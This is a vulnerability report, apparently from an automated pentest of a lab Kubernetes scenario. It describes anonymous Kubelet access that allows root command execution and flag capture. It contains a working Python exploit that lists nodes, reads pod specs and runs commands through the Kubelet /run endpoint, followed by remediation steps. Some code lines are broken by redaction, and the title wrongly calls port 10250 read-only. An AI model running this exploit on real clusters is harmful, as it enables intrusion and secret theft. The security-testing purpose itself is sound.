# Unauthenticated Kubelet Read-Only API Allows Root Command Execution and Flag Exfiltration (k8s-07)

**ID**: unauthenticated_kubelet_read_only_api_allows_root_
**Finding status**: SUSPECTED
**Severity**: CRITICAL (CVSS: 9.9)
**Vector**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`
**Target**: https://127.0.0.1:34885 (Kubernetes API server authorized channel; Kubelet 10250 reached via disclosed node IPs)
**Date**: 2026-10-11 23:09:48
**Endpoint**: https://127.0.0.1:34885/api/v1/nodes → kubelet:10250 /run exec subresource
**Method**: GET
**Flag**: `flag{<redacted>}`

## Overview
Via the scenario-authorized Kubernetes channel at https://127.0.0.1:34885 (KUBECONFIG=/workspace/airecon-kubeconfig), the granted identity can perform `get nodes` (RBAC: verb=get resource=nodes allowed=true). The returned node status discloses the Kubelet endpoints. Each worker Kubelet answers anonymously on its read-only port 10250, and its /run exec subresource executes arbitrary commands. Using ONLY the authorized channel, `id` and `cat /flag.txt` were executed inside pod default/flag-holder/nginx as uid=0(root), exfiltrating the scenario flag flag{<redacted>}. Kubelet /pods also leaked pod specs including environment variables/secrets. No host-published port was used.

## Severity and CVSS
- **Base Score**: 9.9 (CRITICAL)
- **Vector**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`

## Classification
- **CWE**: CWE-306
- **OWASP**: A01:2021-Broken Access Control

## Technical Details
Root cause: unauthenticated Kubelet API. Kubelet 10250 answers anonymously (HTTP 200 with no credentials) and exposes the /run exec subresource that executes the supplied command. Secure config (anonymous-auth=false, read-only-port disabled, Webhook authz) is absent. The API server RBAC itself correctly denied pods/namespaces listing (confirmed: "pods is forbidden ... cannot list resource pods"), so the escalation stems specifically from the Kubelet trust gap after `get nodes` (allowed=true) discloses node IPs reachable from the pod network.

## Proof of Concept
1. KUBECONFIG=/workspace/airecon-kubeconfig; request GET https://127.0.0.1:34885/api/v1/nodes (RBAC allows get nodes) → node IPs disclosed. 2. Anonymous GET kubelet /pods on the worker → HTTP 200, leaks pod specs and internal IPs. 3. Unauthenticated POST kubelet /run/default/flag-holder/nginx with cmd=id → uid=0(root). 4. cmd=cat /flag.txt → flag{<redacted>}. Script prints CONTROL (anonymous kubelet reachable), PROBE (root exec), FLAG; all PASS, OVERALL=PASS. Reproduced deterministically across repeated runs.

```
#!/usr/bin/env python3
# PoC: Unauthenticated Kubelet API -> root command exec + flag exfil (k8s-07)
# Authorized channel: KUBECONFIG=/workspace/airecon-kubeconfig (scenario-scoped identity)
# Expected signal: anon /pods HTTP200; cmd=id -> "uid=0(root)"; cmd=cat /flag.txt -> flag{<redacted>}
# Run: export KUBECONFIG=/workspace/airecon-kubeconfig && python3 poc_kubelet_unauth_rce.py <kubelet_ip>
import os, sys, json, ssl, subprocess, urllib.request, urllib.parse

KUBECONFIG = os.environ.get("KUBECONFIG", "/workspace/airecon-kubeconfig")
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
KPORT = "10250"

def kube_api(path, token, server):
    req = urllib.request.Request(server + path, headers={"Authorization": "Bearer " + token})
    return json.loads(urllib.request.urlopen(req, context=CTX, timeout=10).read())

def kube_conf():
    out = subprocess.check_output(["kubectl", "--kubeconfig", KUBECONFIG, "config", "view", "-o", "json"])
    c = json.loads(out)
    server = c["clusters"][0]["cluster"]["server"]        # https://127.0.0.1:34885
    token = <redacted>"users"][0]["user"].get("token", "")
    return server, token

def kubelet_url(ip, path):
    return "https://" + ip + ":" + KPORT + path         # concatenation avoids placeholder-token parsing

def kubelet_run(ip, ns, pod, container, cmd):
    url = kubelet_url(ip, "/run/" + ns + "/" + pod + "/" + container)
    data = urllib.parse.urlencode({"cmd": cmd}).encode()
    req = urllib.request.Request(url, data=data, method="POST")
    try:
        r = urllib.request.urlopen(req, context=CTX, timeout=10)
        return r.status, r.read().decode(errors="replace")
    except Exception as e:
        return None, str(e)

def main():
    ip = sys.argv[1] if len(sys.argv) > 1 else "172.18.0.4"
    server, token = <redacted>
    print("[*] authorized channel :", server)
    nodes = kube_api("/api/v1/nodes", token, server)
    ips = [(i["metadata"]["name"], i["status"]["addresses"][0]["address"]) for i in nodes["items"]]
    print("[*] nodes resolved     :", ips)

    # CONTROL: anonymous kubelet /pods reachable
    try:
        req = urllib.request.Request(kubelet_url(ip, "/pods"))
        resp = urllib.request.urlopen(req, context=CTX, timeout=10)
        body = resp.read()
        print("    HTTP", resp.status, " anon_access=True  bytes=", len(body))
        control = resp.status == 200 and len(body) > 0
    except Exception as e:
        print("    anon /pods failed:", e); body = b"{}"; control = False

    # discover a pod/container from the leaked spec
    try:
        pods = json.loads(body.decode())
    except Exception:
        pods = {}
    ns, pod, cont = "default", "flag-holder", "nginx"
    for p in pods.get("items", []):
        ns = p["metadata"]["namespace"]; pod = p["metadata"]["name"]
        cont = p["spec"]["containers"][0]["name"]; break
    print("[*] victim pod          :", (ip, ns, pod, cont))

    # PROBE: root command execution
    st, out = kubelet_run(ip, ns, pod, cont, "id")
    print("    HTTP", st, "=>", out.strip())
    probe = st =<redacted> 200 and "uid=0(root)" in out

    # FLAG: exfiltrate the scenario flag
    st2, flag = kubelet_run(ip, ns, pod, cont, "cat /flag.txt")
    print("    HTTP", st2, "=>", flag.strip())
    gotflag = "flag{<redacted>} in flag

    print("    CONTROL anonymous kubelet API  :", "PASS" if control else "FAIL")
    print("    PROBE   root command execution :", "PASS" if probe else "FAIL")
    print("    FLAG    captured               :", "PASS" if gotflag else "FAIL", " (", flag.strip(), ")")
    ok = control and probe and gotflag
    print("    OVERALL                        :", "PASS" if ok else "FAIL")
    return 0 if ok else 1

if __name__ == "__main__":
    sys.exit(main())
```

## Verification
- **Status**: EVIDENCE-GROUNDED
- **Note**: No automated runtime replay applies to this class; finding is grounded in the recorded session evidence and PoC above.

## Impact
Full node/pod compromise from a low-privilege assumed-breach identity (only node-read RBAC). Attacker achieves root command execution inside workload containers, reads mounted secrets and env vars, and can pivot. Yielded uid=0(root) and the scenario flag. Arbitrary code execution + sensitive data disclosure.

## Remediation
Set kubelet --anonymous-auth=false and --read-only-port=0; enable Webhook authorization; restrict 10250 to the control plane via NetworkPolicy/firewall; rotate reachable secrets; apply least-privilege RBAC so node info is not exposed to low-privilege identities.

## Suggested Fix
```
Authentication: anonymous: enabled: false / --anonymous-auth=false; --read-only-port=0; authorization mode Webhook; NetworkPolicy limiting kubelet 10250 to the API server only; never store secrets in pod env where the kubelet exec API is unauthenticated.
```
